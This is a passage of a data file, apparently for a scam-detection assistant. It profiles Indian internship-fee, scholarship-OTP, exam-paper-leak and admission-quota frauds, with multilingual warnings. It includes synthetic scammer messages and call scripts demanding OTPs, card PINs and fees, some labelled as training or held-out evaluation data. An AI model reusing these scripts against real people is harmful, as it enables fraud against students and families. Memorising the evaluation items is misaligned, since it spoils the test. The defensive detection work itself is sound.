      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'held_out_synthetic', text: 'इंस्टाग्राम पर टिकट रीसेल देखकर मैंने Rs. 28,500 भेज दिए, लेकिन नकली ईमेल मिला और सामने वाले ने मुझे व्हाट्सएप पर ब्लॉक कर दिया।', signals: ['too_good_to_true', 'fake_document', 'off_platform_move'], next: 'ठगी की रकम म्यूल खाते में जा चुकी है; तुरंत शिकायत दर्ज करें।', interv: 'बैंक को सूचित करें, चैट के स्क्रीनशॉट संभालें और 1930 पर कॉल करें।' }
    ],
    warning: {
      en: 'This resembles a Fake Event/Travel Ticket Resale pattern. Snoopy flags pattern risk rather than certainty, but paying strangers via personal UPI or QR codes for sold-out tickets carries high loss risk. Use only official platform resale features.',
      hinglish: 'Yeh message ek jaane-pehchaane Fake Ticket Resale pattern se milta-julta lag raha hai. Sold-out show ya travel ticket ke liye personal UPI/QR par advance bhejna risky hai. Sirf official platform transfer feature use karein.',
      hi: 'यह संदेश नकली टिकट रीसेल घोटाले के पैटर्न जैसा लग रहा है। किसी अनजान व्यक्ति को व्यक्तिगत यूपीआई या क्यूआर कोड से एडवांस पैसे भेजना असुरक्षित है। कृपया केवल आधिकारिक टिकटिंग प्लेटफॉर्म का उपयोग करें।'
    },
    preventive_actions: [
      'Buy or transfer event and travel tickets exclusively inside the official ticketing app.',
      'Never send repeat UPI transfers when a seller claims your first payment did not reflect.',
      'Verify booking IDs directly in the official app, never from email PDFs or screenshots.'
    ],
    recovery: [
      'Raise a UPI dispute immediately in your payment app and contact your bank fraud desk.',
      'Save all chat logs, QR images, fake email headers, and UTR numbers as evidence.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 immediately.',
      'Submit a complaint on cybercrime.gov.in with payment UTRs and Instagram/WhatsApp handles.'
    ],
    extra_cross_refs: [
      { scam_id: 19, relation: 'shared_pretext' },
      { scam_id: 51, relation: 'shared_channel_mechanism' },
      { scam_id: 56, relation: 'shared_pretext' },
      { scam_id: 58, relation: 'escalation_neighbor' }
    ],
    likely_next: [34, 58],
    extra_sources: []
  },

  22: {
    aliases: ['Fake College Internship Fee Scam', 'AICTE Lookalike Internship Fraud', 'Stipend Registration Deposit Scam', 'नकली इंटर्नशिप सर्टिफिकेट स्कैम'],
    category: 'employment_internship_fee',
    taxonomy: { domain: 'employment', vector: 'whatsapp', fraud_type: 'advance_fee_fake_internship', impersonated_entity_type: 'employer' },
    risk_level: 'high',
    severity: { financial_impact: 'medium', identity_risk: 'medium', urgency_pressure: 'medium', target_vulnerability: ['college_students', 'freshers'] },
    profile: {
      what_it_is: 'Scammers circulate Google Forms in college WhatsApp and Telegram groups advertising high-stipend remote internships with no interview. They collect Rs. 150-500 registration fees or Rs. 10,000 security deposits, run fake WhatsApp onboarding with meaningless copy-paste tasks, demand certificate verification fees, and delete the group without paying any stipend.',
      summary: 'Viral college WhatsApp forms promise no-interview paid internships, charge refundable registration or certificate fees, and vanish before paying stipends.',
      boundaries: {
        includes: ['Google Form internship ads in student groups with registration/security fees', 'WhatsApp-group copy-paste tasks followed by certificate verification charges', 'Fake AICTE or startup-certified internship portals'],
        excludes: ['Full-time corporate HR placement rackets (#25)', 'Crypto/prepaid task-deposit scams (#9)'],
        closest_confusable_scam_ids: [4, 5, 9, 25]
      },
      how_it_unfolds: 'A peer-forwarded message claims a startup or NGO needs remote interns for Rs. 15,000/month with only a Rs. 250 refundable registration fee. Students fill out a Google Form, get added to a muted WhatsApp group with motivational posts and busywork, are pressed for larger training-kit or certificate fees, and eventually get kicked out or receive a worthless template PDF.',
      updated_variants: ['Lookalike AICTE internship portals collecting student fees', 'Fake NGO/ISO-certified HR internship WhatsApp groups', 'Escalation from Rs. 250 form fee to Rs. 10,000 laptop/security deposit'],
      how_it_was_exposed: 'Covered in Times of India (Bengaluru & Ahmedabad GU student cases, ₹10,000 deposit fraud), Reddit r/india NGO internship reports, and AICTE Internship Portal advisories.',
      actor_profile: 'Student-targeted advance-fee operators running bulk Google Forms and disposable WhatsApp groups.',
      typical_targets: ['college_students', 'engineering_and_mba_freshers', 'remote_intern_seekers'],
      typical_channels: ['whatsapp', 'email', 'telegram', 'fake_website'],
      scammer_goal: 'Mass collection of small registration fees and escalated deposit charges',
      what_they_steal: ['registration_and_certificate_fees', 'student_personal_data'],
      artifacts_requested: ['registration_fee', 'google_form_pii', 'certificate_verification_fee']
    },
    tactic_tags: ['advance_fee', 'small_fee_hook', 'viral_forwarding', 'too_good_to_true', 'task_based_hook', 'fake_document', 'data_harvest', 'escalation_chain'],
    psychological_triggers: ['career_anxiety', 'peer_social_proof', 'low_friction_anchor', 'fomo_scarcity'],
    keywords_hinglish: ['internship registration fee', 'refundable security deposit', 'college group mein form', 'no interview stipend', 'certificate verification charge', 'google form bharo', 'stipend nahi mila'],
    keywords_hi: ['नकली इंटर्नशिप ऑफर', 'रजिस्ट्रेशन फीस रिफंडेबल', 'बिना इंटरव्यू स्टाइपेंड', 'कॉलेज व्हाट्सएप ग्रुप फॉर्म', 'सर्टिफिकेट वेरिफिकेशन चार्ज', 'सिक्योरिटी डिपॉजिट मांगना', 'ग्रुप डिलीट कर दिया'],
    weighted_keywords: [
      { term: 'refundable security deposit', lang: 'en', weight: 0.90 },
      { term: 'certificate verification fee', lang: 'en', weight: 0.90 },
      { term: 'no interview', lang: 'en', weight: 0.80 },
      { term: 'registration fee refundable', lang: 'hinglish', weight: 0.88 },
      { term: 'college group mein google form', lang: 'hinglish', weight: 0.84 },
      { term: 'रिफंडेबल रजिस्ट्रेशन फीस', lang: 'hi', weight: 0.90 },
      { term: 'सर्टिफिकेट के लिए वेरिफिकेशन चार्ज', lang: 'hi', weight: 0.90 }
    ],
    benign_lookalikes: [
      'Verified campus placement cell internship listings or official AICTE portal postings that never charge students to apply or get certified.',
      'Corporate internship offer letter sent from an official company domain after a real technical or HR interview.'
    ],
    hi_user_reports: [
      'हमारे कॉलेज व्हाट्सएप ग्रुप में एक गूगल फॉर्म आया जिसमें Rs. 15,000 स्टाइपेंड वाली इंटर्नशिप का दावा था। मैंने Rs. 250 रिफंडेबल फीस भरी लेकिन कोई ऑफर लेटर नहीं मिला।',
      'दो हफ्ते तक ग्रुप में कॉपी-पेस्ट काम करवाने के बाद उन्होंने सर्टिफिकेट वेरिफिकेशन चार्ज मांगा और फिर पूरा व्हाट्सएप ग्रुप डिलीट कर दिया।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'WFH Internship! Rs. 15,000/month stipend + ISO certificate, no interview. Forward to classmates!', cues: ['viral_forwarding', 'too_good_to_true'], intervention: 'Do not assume a forwarded college-group message has been vetted by your placement cell.', risk: 'medium' },
      { phase: 'capture', phrase: 'Fill this Google Form at hxxps://intern-apply-form[.]example/reg and pay Rs. 250 refundable fee.', cues: ['small_fee_hook', 'data_harvest', 'advance_fee'], intervention: 'Genuine internships never charge students a registration fee to apply.', risk: 'medium' },
      { phase: 'pretext_setup', phrase: 'Welcome batch! Today copy 20 company names into the sheet; offer letter comes after induction.', cues: ['task_based_hook', 'social_proof'], intervention: 'Watch out for WhatsApp-only onboarding with no official email, NDA, or reporting manager.', risk: 'high' },
      { phase: 'escalation', phrase: 'Pay Rs. 1,500 certificate verification fee or Rs. 10,000 refundable laptop deposit to unlock stipend.', cues: ['escalation_chain', 'payment_request', 'fake_document'], intervention: 'Never pay extra fees to unlock an internship stipend or certificate.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Admin deleted the WhatsApp group; the downloaded PDF certificate has no verifiable address.', cues: ['fake_document'], intervention: 'Warn classmates in the college group and report the payment handle on 1930.', risk: 'high' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'Internship opportunity for all students! Work from home, certificate plus stipend Rs. 15,000/month. No interview. Registration only Rs. 250 (refundable). Fill this form at hxxps://campus-intern-apply[.]example/form. Limited slots, forward to your classmates.', signals: ['viral_forwarding', 'too_good_to_true', 'small_fee_hook'], next: 'Form collects student phone/UPI and asks for payment before issuing an offer.', interv: 'Check with your college placement cell or AICTE portal; never pay to apply for an internship.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'Dear Candidate, congratulations! You are selected for the HR internship. Pay the refundable security deposit of Rs. 2,500 to UPI 98xxxxxx12 or hr-intern@okicici to receive your offer letter and joining kit. This amount is refunded with your first stipend.', signals: ['advance_fee', 'payment_request'], next: 'Victim is added to a busywork WhatsApp group and pressed for further verification charges.', interv: 'Legitimate companies never charge a security deposit before issuing an offer letter.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Good morning interns! Today task: copy 20 company names into the sheet. Your completion certificate will be issued after the Rs. 999 verification fee. Share the payment screenshot in this group.', signals: ['task_based_hook', 'escalation_chain', 'advance_fee'], next: 'Once fees are collected, the WhatsApp group is muted or deleted with zero stipend paid.', interv: 'Stop paying immediately and warn peers in your college WhatsApp group.' }
    ],
    extra_samples: [
      { stage_no: 3, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Welcome Batch 14 interns! Induction call is at 6 PM. Keep posting daily attendance in the group. No need for an NDA or corporate email—all stipend tracking happens here.', signals: ['task_based_hook', 'off_platform_move'], next: 'Operator delays stipend and introduces training-kit or certificate fees.', interv: 'Lack of an official company email domain or signed agreement is a major warning sign.' },
      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'dev', text: 'A Google Form was shared in our hostel group promising an internship with a Rs. 15,000 stipend. I paid Rs. 250 registration and Rs. 1,200 for a certificate, then the admin deleted the group.', signals: ['viral_forwarding', 'small_fee_hook', 'escalation_chain'], next: 'Group disappears and scammers target fresh college batches.', interv: 'Alert your college placement office and report the UPI handle at cybercrime.gov.in.' },
      { stage_no: 1, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'College students ke liye WFH internship! No interview, direct selection, Rs. 12,000 stipend + ISO certificate. Sirf Rs. 250 refundable registration fees hai, link hxxps://intern-cell[.]example/join pe form bharo.', signals: ['too_good_to_true', 'small_fee_hook', 'viral_forwarding'], next: 'Registration ke baad certificate ya laptop deposit maanga jayega.', interv: 'Kisi bhi internship ke liye Google Form par registration fees bilkul mat dein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'Interns dhyan dein, aapka stipend ready hai par pehle Rs. 1,500 certificate verification charge bhejna hoga. Screenshot group mein daalo warna stipend hold ho jayega.', signals: ['escalation_chain', 'advance_fee', 'deadline'], next: 'Paise bhejne ke baad group delete kar diya jayega.', interv: 'Stipend lene ke liye kabhi verification fee nahi lagti; turant ruk jaayein.' },
      { stage_no: 2, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'छात्रों के लिए घर से काम की इंटर्नशिप! बिना इंटरव्यू चयन, Rs. 15,000 मासिक स्टाइपेंड और सर्टिफिकेट। अभी लिंक hxxps://student-intern[.]example/apply पर फॉर्म भरें और Rs. 250 रिफंडेबल शुल्क जमा करें।', signals: ['too_good_to_true', 'small_fee_hook', 'link_click'], next: 'शुल्क लेने के बाद फर्जी व्हाट्सएप ग्रुप में जोड़कर और पैसे मांगे जाएंगे।', interv: 'इंटर्नशिप के नाम पर किसी भी फॉर्म या लिंक पर पैसे जमा न करें।' },
      { stage_no: 4, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'प्रिय छात्र, आपका एचआर इंटर्नशिप सर्टिफिकेट तैयार है। स्टाइपेंड रिलीज करने के लिए Rs. 2,000 सिक्योरिटी डिपॉजिट यूपीआई 98xxxxxx12 पर भेजें, यह राशि पहले वेतन के साथ वापस मिलेगी।', signals: ['advance_fee', 'escalation_chain', 'payment_request'], next: 'राशि देने पर भी कोई स्टाइपेंड नहीं मिलेगा और संपर्क बंद हो जाएगा।', interv: 'सर्टिफिकेट या स्टाइपेंड के लिए कोई सुरक्षा राशि न दें; AICTE पोर्टल पर जांच करें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'कॉलेज के ग्रुप में आए लिंक से मैंने Rs. 250 देकर इंटर्नशिप ज्वाइन की। दो हफ्ते बाद उन्होंने सर्टिफिकेट के नाम पर Rs. 1,500 मांगे और ग्रुप डिलीट कर दिया।', signals: ['viral_forwarding', 'small_fee_hook', 'escalation_chain'], next: 'अन्य छात्रों को भी इसी तरह ठगा जा सकता है।', interv: 'कॉलेज ग्रुप में सभी को सावधान करें और 1930 या cybercrime.gov.in पर शिकायत दर्ज करें।' },
      { stage_no: 5, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Admin Notice: Batch 14 WhatsApp group is now permanently closed. Download your completion PDF at hxxps://intern-cert-portal[.]example/cert; stipend desk is no longer reachable.', signals: ['fake_document', 'escalation_chain'], next: 'Group vanishes and operators stop responding to stipend queries.', interv: 'Preserve group screenshots, Google Form links, and UPI receipts and report on 1930.' }
    ],
    warning: {
      en: 'This closely matches a Fake Internship Certificate / Registration-Fee pattern. Snoopy highlights pattern risk rather than certainty, but real employers and AICTE-listed internships do not charge registration, security, or certificate fees. Verify with your placement cell.',
      hinglish: 'Yeh message Fake Internship Registration-Fee pattern se milta-julta lag raha hai. Asli companies ya AICTE internships kabhi registration ya certificate verification fees nahi maangti. Apne college placement cell se verify karein.',
      hi: 'यह संदेश नकली इंटर्नशिप और रजिस्ट्रेशन फीस घोटाले जैसा प्रतीत होता है। वास्तविक कंपनियां या आधिकारिक पोर्टल इंटर्नशिप के लिए आवेदन, सर्टिफिकेट या सुरक्षा शुल्क नहीं मांगते। कृपया अपने कॉलेज प्लेसमेंट सेल से पुष्टि करें।'
    },
    preventive_actions: [
      'Never pay a registration, training, or certificate verification fee for an internship.',
      'Verify opportunities on the official AICTE Internship Portal or the company’s official careers page.',
      'Confirm forwarded student-group offers with your college placement coordinator.'
    ],
    recovery: [
      'Stop paying further charges and warn classmates in the forwarding WhatsApp group.',
      'Dispute the UPI payment in your bank app and retain the Google Form URL and chat screenshots.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 or report at cybercrime.gov.in.',
      'Report impersonation of AICTE or known companies to your college administration.'
    ],
    extra_cross_refs: [
      { scam_id: 4, relation: 'shared_pretext' },
      { scam_id: 5, relation: 'shared_pretext' },
      { scam_id: 9, relation: 'escalation_neighbor' }
    ],
    likely_next: [25, 9],
    extra_sources: []
  },

  23: {
    aliases: ['NSP Scholarship OTP Fraud', 'NEET/JEE Paper Leak Telegram Scam', 'Scholarship Processing-Fee Scam', 'नकली छात्रवृत्ति और पेपर लीक स्कैम'],
    category: 'government_education_scam',
    taxonomy: { domain: 'government_legal', vector: 'sms', fraud_type: 'scholarship_fee_and_exam_leak_fraud', impersonated_entity_type: 'govt_tax' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'high', urgency_pressure: 'high', target_vulnerability: ['students', 'parents', 'competitive_exam_aspirants'] },
    profile: {
      what_it_is: 'Fraudsters exploit scholarship deadlines and exam anxiety in two linked ways: fake National Scholarship Portal messages/calls demanding processing fees or OTPs to release held funds, and Telegram channels selling fake leaked NEET/board exam papers for booking deposits before sending blank or password-locked PDFs.',
      summary: 'Fake scholarship portals/callers demand processing fees or OTPs to release grants, while Telegram channels sell fake leaked exam papers as blank PDFs.',
      boundaries: {
        includes: ['Fake NSP/state scholarship release calls or lookalike portal links asking for fees or OTPs', 'Telegram/WhatsApp channels selling leaked exam papers via booking deposits and locked PDFs'],
        excludes: ['Coaching/college admission seat guarantees (#24)', 'Generic government scheme pension/subsidy lures (#72)'],
        closest_confusable_scam_ids: [22, 24, 72]
      },
      how_it_unfolds: 'Students receive urgent SMS or calls claiming their scholarship will lapse unless a Rs. 499 fee is paid or an OTP is shared on a cloned portal. In the exam-leak variant, aspirants on Telegram pay Rs. 5,000 booking and Rs. 12,500-50,000 for a password-protected PDF that turns out blank or unrelated before the admin blocks them.',
      updated_variants: ['OTR-number phishing clones of scholarships.gov.in', 'Telegram NEET/JEE/board paper-leak bots demanding crypto or UPI', 'Password-locked dummy PDFs used for secondary unlock extortion'],
      how_it_was_exposed: 'Exposed by Chennai Police advisories on scholarship OTP fraud, ThePrint investigation into NEET Telegram paper scams, National Scholarship Portal notices, and I4C guidelines.',
      actor_profile: 'Student-focused phishing operators and Telegram exam-leak fraudsters.',
      typical_targets: ['scholarship_applicants', 'neet_jee_aspirants', 'parents'],
      typical_channels: ['sms', 'telegram', 'phone_call', 'fake_website'],
      scammer_goal: 'Advance processing/booking fees and bank/OTP credential theft',
      what_they_steal: ['processing_and_booking_fees', 'bank_otp_and_card_data'],
      artifacts_requested: ['processing_fee', 'otp', 'bank_account_details', 'pdf_unlock_fee']
    },
    tactic_tags: ['authority_impersonation', 'lookalike_domain', 'small_fee_hook', 'advance_fee', 'otp_request', 'deadline', 'urgency', 'fake_document'],
    psychological_triggers: ['deadline_panic', 'exam_anxiety', 'authority_compliance', 'loss_aversion'],
    keywords_hinglish: ['scholarship hold pe hai', 'otp batao release hoga', 'neet paper leak telegram', 'processing fee 499', 'password pdf bheja', 'scholarship cancel ho jayegi', 'booking amount bhejo'],
    keywords_hi: ['छात्रवृत्ति होल्ड पर है', 'प्रोसेसिंग फीस मांगी', 'स्कॉलरशिप रिलीज के लिए ओटीपी', 'लीक पेपर टेलीग्राम चैनल', 'बुकिंग अमाउंट भेजें', 'पासवर्ड प्रोटेक्टेड खाली पीडीएफ', 'आवेदन रद्द होने की धमकी'],
    weighted_keywords: [
      { term: 'scholarship is on hold', lang: 'en', weight: 0.90 },
      { term: 'leaked exam paper', lang: 'en', weight: 0.90 },
      { term: 'share otp to release', lang: 'en', weight: 0.94 },
      { term: 'scholarship release ke liye otp', lang: 'hinglish', weight: 0.94 },
      { term: 'neet paper pdf booking amount', lang: 'hinglish', weight: 0.90 },
      { term: 'छात्रवृत्ति के लिए ओटीपी बताएं', lang: 'hi', weight: 0.94 },
      { term: 'लीक पेपर पीडीएफ बुकिंग', lang: 'hi', weight: 0.90 }
    ],
    benign_lookalikes: [
      'Official National Scholarship Portal SMS/email directing students to check status solely by logging into scholarships[.]gov[.]in without paying any fee.',
      'Official NTA/board admit card and exam schedule notices published on .gov.in or .nic.in domains.'
    ],
    hi_user_reports: [
      'मुझे मैसेज आया कि मेरी Rs. 10,000 की छात्रवृत्ति अटक गई है और शाम 6 बजे से पहले Rs. 499 प्रोसेसिंग फीस भरनी होगी, वरना आवेदन रद्द हो जाएगा।',
      'टेलीग्राम पर नीट का असली पेपर देने का दावा करके Rs. 5,000 बुकिंग और फिर Rs. 25,000 लिए, लेकिन भुगतान के बाद खाली पीडीएफ भेजकर मुझे ब्लॉक कर दिया।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'Urgent: Scholarship of Rs. 10,000 on hold; verify OTR before 6 PM or application lapses.', cues: ['deadline', 'authority_impersonation'], intervention: 'Check your scholarship status only by typing scholarships.gov.in directly.', risk: 'medium' },
      { phase: 'delivery_or_pivot', phrase: 'Open our verification portal hxxps://nsp-scholarship-verify[.]example/otr or join Telegram @ExamPaperConfirm.', cues: ['lookalike_domain', 'off_platform_move'], intervention: 'Government scholarship portals always end in .gov.in or .nic.in.', risk: 'high' },
      { phase: 'extraction', phrase: 'Pay Rs. 499 processing fee or Rs. 5,000 paper booking deposit to UPI 98xxxxxx12.', cues: ['small_fee_hook', 'advance_fee', 'payment_request'], intervention: 'Official scholarships never charge processing fees, and buying leaked papers is both fraudulent and illegal.', risk: 'high' },
      { phase: 'credential_capture', phrase: 'Tell me the OTP you received to verify your bank account and credit the scholarship / unlock the PDF password.', cues: ['otp_request', 'credential_harvest', 'fake_document'], intervention: 'Never share an OTP or bank card CVV with any helpdesk caller.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Account debited or blank password-protected PDF delivered; Telegram channel deleted.', cues: ['escalation_chain'], intervention: 'Stop communicating, freeze compromised bank cards, and report on 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 1, source_type: 'scammer_message', text: 'Dear student, your scholarship of Rs. 10,000 is on hold due to bank verification. Pay Rs. 499 processing fee at hxxps://nsp-scholar-verify[.]example/claim before 6 PM today or your application will be rejected. - Scholarship Cell', signals: ['authority_impersonation', 'small_fee_hook', 'lookalike_domain', 'deadline'], next: 'Site collects bank details, card CVV, and OTP to drain the account.', interv: 'Official scholarships never ask for a processing fee; check only on scholarships.gov.in.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'NEET 2026 original paper confirmed. Booking Rs. 5,000. Full PDF Rs. 25,000. Payment only to UPI 98xxxxxx12 or exam-leak@ybl. PDF password shared after payment. No timepass, only serious students.', signals: ['advance_fee', 'payment_request', 'fake_document'], next: 'Channel sends a blank or locked PDF and demands an unlock fee before blocking.', interv: 'Ignore leaked-paper offers; they are scams delivering blank files and carry legal risk.' },
      { stage_no: 4, source_type: 'scammer_call_script', text: 'Madam, I am calling from the National Scholarship Portal helpdesk. Your Rs. 18,000 grant is approved but your account is not verified. Tell me the OTP you received right now and I will release it immediately.', signals: ['authority_impersonation', 'otp_request', 'urgency'], next: 'Caller uses the OTP to debit the victim’s bank account.', interv: 'Hang up immediately; no government helpdesk ever asks for your OTP.' }
    ],
    extra_samples: [
      { stage_no: 2, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'National Scholarship Portal Verification: Enter your OTR ID, bank account number, debit card PIN, and OTP at hxxps://scholar-otr-update[.]example/login to receive pending DBT funds.', signals: ['lookalike_domain', 'credential_harvest', 'otp_request'], next: 'Submitted card and OTP details are used for unauthorized transactions.', interv: 'Close the page; real DBT portals never collect card PINs or OTPs to credit scholarships.' },
      { stage_no: 5, lang: 'en', channel: 'telegram', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'Your PDF is delivered. To receive the 6-digit password for the Physics section, clear the remaining Rs. 12,500 server charge within 20 minutes or your ID will be removed from the channel.', signals: ['escalation_chain', 'fake_document', 'deadline'], next: 'Even after paying, the PDF remains blank or unusable and the admin blocks the student.', interv: 'Do not pay another rupee; exit the Telegram channel and report the payment handle.' },
      { stage_no: 1, lang: 'hinglish', channel: 'sms', source_type: 'scammer_message', split: 'train', text: 'Aapki Rs. 12,000 ki scholarship bank verify na hone se ruk gayi hai. Aaj shaam 5 baje se pehle hxxps://scholarship-release[.]example/pay par Rs. 499 fee jama karein warna form cancel hoga.', signals: ['small_fee_hook', 'lookalike_domain', 'deadline'], next: 'Link par card aur OTP maang kar account se paise nikale jayenge.', interv: 'Government scholarship ke liye koi fee nahi lagti; sirf scholarships.gov.in dekhein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'dev', text: 'Beta main Scholarship Helpdesk se bol raha hoon. Aapka Rs. 10,000 credit karne ke liye phone pe 6 digit ka OTP aaya hoga, jaldi batao warna file band ho jayegi.', signals: ['authority_impersonation', 'otp_request', 'urgency'], next: 'OTP batate hi bank account ya UPI se paisa kat jayega.', interv: 'Scholarship paane ke liye kabhi OTP nahi batana hota, phone turant kaatein.' },
      { stage_no: 1, lang: 'hi', channel: 'sms', source_type: 'scammer_message', split: 'train', text: 'प्रिय छात्र, बैंक सत्यापन के कारण आपकी Rs. 10,000 की छात्रवृत्ति रुकी हुई है। आज शाम 6 बजे से पहले लिंक hxxps://nsp-claim-portal[.]example/verify पर Rs. 499 शुल्क भरें, अन्यथा आवेदन निरस्त हो जाएगा।', signals: ['authority_impersonation', 'small_fee_hook', 'deadline'], next: 'नकली पोर्टल बैंक विवरण और ओटीपी चुराकर खाते से रकम निकाल लेगा।', interv: 'सरकारी छात्रवृत्ति के लिए कोई शुल्क नहीं लगता; केवल scholarships.gov.in पर जांच करें।' },
      { stage_no: 3, lang: 'hi', channel: 'telegram', source_type: 'scammer_message', split: 'train', text: 'नीट परीक्षा का असली पेपर उपलब्ध है। सीट बुक करने के लिए Rs. 5,000 अभी 98xxxxxx12 पर यूपीआई करें, पूरा पीडीएफ और पासवर्ड पेमेंट के तुरंत बाद मिलेगा।', signals: ['advance_fee', 'payment_request', 'fake_document'], next: 'भुगतान के बाद खाली या लॉक पीडीएफ भेजकर और पैसे मांगे जाएंगे।', interv: 'पेपर लीक के दावों पर भरोसा न करें; यह पूरी तरह से ठगी और गैरकानूनी है।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'held_out_synthetic', text: 'स्कॉलरशिप हेल्पडेस्क के नाम से एक मैडम ने कॉल किया और कहा कि 10 मिनट में OTP नहीं बताया तो छात्रवृत्ति लैप्स हो जाएगी; डर के कारण मैंने OTP बता दिया और पैसे कट गए।', signals: ['authority_impersonation', 'otp_request', 'deadline'], next: 'बैंक खाते से आगे की निकासी रोकने के लिए तुरंत कार्रवाई करें।', interv: 'तुरंत बैंक को सूचित करें और 1930 पर साइबर क्राइम शिकायत दर्ज करें।' }
    ],
    warning: {
      en: 'This closely matches a Fake Scholarship / Exam-Paper Leak scam pattern. Snoopy highlights pattern risk rather than certainty, but real government scholarships never charge release fees or ask for OTPs, and leaked exam-paper offers are fraudulent. Verify only on .gov.in portals.',
      hinglish: 'Yeh message Fake Scholarship ya Exam-Paper Leak pattern se milta-julta lag raha hai. Asli sarkari scholarship release karne ke liye kabhi fee ya OTP nahi maangti, aur Telegram paper leak offers fraud hote hain. Sirf .gov.in portal check karein.',
      hi: 'यह संदेश नकली छात्रवृत्ति या परीक्षा पेपर लीक घोटाले जैसा प्रतीत होता है। सरकारी छात्रवृत्ति जारी करने के लिए कभी कोई शुल्क या ओटीपी नहीं मांगा जाता, और पेपर लीक के दावे धोखाधड़ी हैं। कृपया केवल आधिकारिक .gov.in वेबसाइट से जांच करें।'
    },
    preventive_actions: [
      'Check scholarship status strictly on scholarships.gov.in or your official state .gov.in portal.',
      'Never pay a processing fee or share an OTP/card CVV to release any scholarship.',
      'Ignore all Telegram or WhatsApp claims offering leaked exam papers.'
    ],
    recovery: [
      'If you shared an OTP or card details, call your bank immediately to block the card and freeze transactions.',
      'Preserve the phishing URL, Telegram handle, and UPI transaction reference.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 immediately.',
      'Report at cybercrime.gov.in and report fraudulent Telegram channels in-app.'
    ],
    extra_cross_refs: [
      { scam_id: 44, relation: 'shared_channel_mechanism' },
      { scam_id: 45, relation: 'shared_channel_mechanism' },
      { scam_id: 72, relation: 'impersonation_sibling' }
    ],
    likely_next: [31, 44, 59],
    extra_sources: [
      {
        title: 'Cyber Safety DOs and DON\'Ts',
        publisher: 'Indian Cybercrime Coordination Centre (I4C), MHA',
        url: 'https://i4c.mha.gov.in/cyber-awareness-material/book/DOs%20Donts%20English.pdf',
        supports: 'Official MHA/I4C guidance warning students and citizens never to share OTPs or pay processing fees to unverified callers claiming to release government benefits.'
      }
    ]
  },

  24: {
    aliases: ['Fake MBBS Management Quota Scam', 'Fake University Seat-Blocking Scam', 'Direct College Admission Fraud', 'नकली कॉलेज एडमिशन सीट स्कैम'],
    category: 'impersonation_education_admission',
    taxonomy: { domain: 'impersonation', vector: 'whatsapp', fraud_type: 'fake_admission_quota_advance_fee', impersonated_entity_type: 'none' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'medium', urgency_pressure: 'high', target_vulnerability: ['neet_jee_students', 'parents'] },
    profile: {
      what_it_is: 'Agents operate out of rented furnished offices, cloned college websites, and WhatsApp groups promising guaranteed MBBS, engineering, or MBA seats under management or NRI quota without official counselling. They extract lakhs in seat-blocking donations to personal/consultancy accounts, issue sealed fake provisional letters, and vanish.',
      summary: 'Education agents with cloned college sites and fake admission letters demand lakhs in personal accounts for guaranteed management/NRI quota seats.',
      boundaries: {
        includes: ['Unverified admission agents promising direct/management/NRI quota seats outside official counselling', 'Cloned university websites and forged sealed provisional admission letters', 'Personal or consultancy account transfers for seat blocking'],
        excludes: ['Scholarship fee or exam-paper leak scams (#23)', 'Job placement backdoor fees (#25)'],
        closest_confusable_scam_ids: [22, 23, 25]
      },
      how_it_unfolds: 'Targeting families anxious after entrance exam scores, agents invite parents to a temporary furnished office or contact them on WhatsApp pretending to be the college admission cell. Claiming only two unofficial quota seats remain before 5 PM, they take a large seat-blocking donation into a consultancy account, send a forged UGC/NMC-stamped letter, demand balance fees, and shut the office.',
      updated_variants: ['Cloned private medical college websites with lookalike domains', 'Multi-state NEET admission syndicates with fake counselling portals', 'Fake UGC-approved university listings'],
      how_it_was_exposed: 'Reported by Times of India (Gurgaon ₹4.7 crore MBBS admission gang; Lucknow ₹100 crore NEET admission racket; UGC fake-university advisories) and official UGC notices.',
      actor_profile: 'Organized admission-consultancy fraud rings renting temporary offices and running cloned university portals.',
      typical_targets: ['parents_of_aspirants', 'neet_jee_candidates', 'private_college_seekers'],
      typical_channels: ['whatsapp', 'phone_call', 'email', 'fake_website'],
      scammer_goal: 'Extraction of multi-lakh seat-blocking and donation transfers',
      what_they_steal: ['large_donation_transfers', 'student_academic_documents'],
      artifacts_requested: ['seat_blocking_payment', 'nri_quota_donation', 'academic_certificates']
    },
    tactic_tags: ['impersonation', 'fake_document', 'lookalike_domain', 'advance_fee', 'secrecy', 'deadline', 'urgency', 'escalation_chain'].map(t => t === 'impersonation' ? 'authority_impersonation' : t),
    psychological_triggers: ['parental_anxiety', 'scarcity_fomo', 'secrecy_exclusivity', 'authority_theatre'],
    keywords_hinglish: ['management quota seat confirmed', 'direct admission bina counselling', 'seat blocking amount bhejo', 'nri quota adjust ho jayega', 'kisi ko batana mat', 'fake provisional admission letter', 'donation deke seat pakki'],
